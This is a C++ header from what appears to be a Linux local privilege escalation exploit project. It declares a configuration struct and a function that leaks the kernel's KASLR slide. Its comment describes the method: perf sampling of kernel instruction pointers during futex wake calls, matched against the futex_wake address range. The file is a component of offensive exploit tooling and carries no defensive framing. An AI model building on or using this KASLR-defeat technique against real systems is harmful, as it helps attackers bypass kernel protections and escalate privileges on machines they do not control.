#ifndef LSPRIVILEGE_ROUTE_SIGRETURN_KASLR_SLIDE_H
#define LSPRIVILEGE_ROUTE_SIGRETURN_KASLR_SLIDE_H

#include <cstdint>
#include <optional>

namespace lsprivilege::route::sigreturn {
    /* Perf-based KASLR slide leak: sample kernel instruction pointers while
     * calling futex(FUTEX_WAKE_PRIVATE) and match the known futex_wake range.
     * Every value is profile-driven; the function returns nullopt when the
     * event cannot be opened or the sample does not reach the vote bound. */
    struct SlideLeakConfig final {
        std::uintptr_t image_text_base = 0;
        std::uint64_t futex_wake_off = 0;
        std::uint64_t futex_wake_size = 0;
        std::uint64_t kaslr_align = 0;
    };

    [[nodiscard]] std::optional<std::uintptr_t> leak_kaslr_slide(
        const SlideLeakConfig &config) noexcept;
} // namespace lsprivilege::route::sigreturn

#endif
